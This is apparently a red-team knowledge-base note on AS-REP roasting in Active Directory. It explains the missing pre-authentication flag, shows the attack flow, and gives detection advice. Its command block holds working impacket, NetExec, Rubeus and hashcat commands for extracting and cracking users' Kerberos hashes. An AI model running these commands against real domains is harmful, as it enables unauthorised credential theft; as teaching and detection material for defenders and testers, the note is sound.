---
note_id: AD-2-05
title: "AS-REP roasting"
type: technique
phase: initial
mitre: [T1558.004]
impact_tier: standard
state_modifying: false
tools: [rubeus, impacket, hashcat]
canvas_node_id: abc206bc818c
tags: [active-directory, technique, phase/initial, mitre/T1558.004]
---

# AS-REP roasting

**MITRE:** `T1558.004`  |  **Phase:** `initial`  |  **Tools:** `rubeus`, `impacket`, `hashcat`
> **Detection:** 4768 with pre-authentication disabled.

---

### Affected object / attribute
**User object** with **`DONT_REQUIRE_PREAUTH`** (`userAccountControl` bit `0x400000`).

### Concept (deep)
Accounts without pre-authentication return an **AS-REP** encrypted with the user’s key **without prior authentication**. The attacker extracts the encrypted blob and cracks it offline.

### Attack flow (Mermaid)
```mermaid
sequenceDiagram
    participant A as Unauthenticated attacker
    participant KDC
    A->>KDC: AS-REQ (no preauth) for user
    KDC-->>A: AS-REP encrypted with user key
    A->>A: hashcat -m 18200
```

### Exhaustive commands
```bash
# ── Impacket ─────────────────────────────────────────────────────────
impacket-GetNPUsers corp.local/ -usersfile users.txt \
  -dc-ip 10.10.10.5 -format hashcat -outputfile asrep.txt

# ── NetExec ──────────────────────────────────────────────────────────
nxc ldap 10.10.10.5 -u lowpriv -p 'Password123!' --asreproast asrep.txt

# ── Rubeus (Windows) ─────────────────────────────────────────────────
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt

# ── Crack ────────────────────────────────────────────────────────────
hashcat -m 18200 asrep.txt rockyou.txt
```

### Detection
**4768 `PreAuthType=0`** for accounts that normally require preauth.

---

## Connections
- **Parent MOC:** [[02 - Initial Access & Foothold]]
- **Upstream / Prerequisites:** [[M1 - Target Attack Map]] *(no pre-auth)*
- **Downstream / Next Steps:** [[M2 - Domain Foothold]] *(cracked TGT)*
- **Related Concepts:** [[Kerberoasting]], [[Password spraying]]
- **Tools Used:** [[Rubeus]], [[impacket]], [[hashcat]]
- **Visual Map:** [[AD.canvas]]
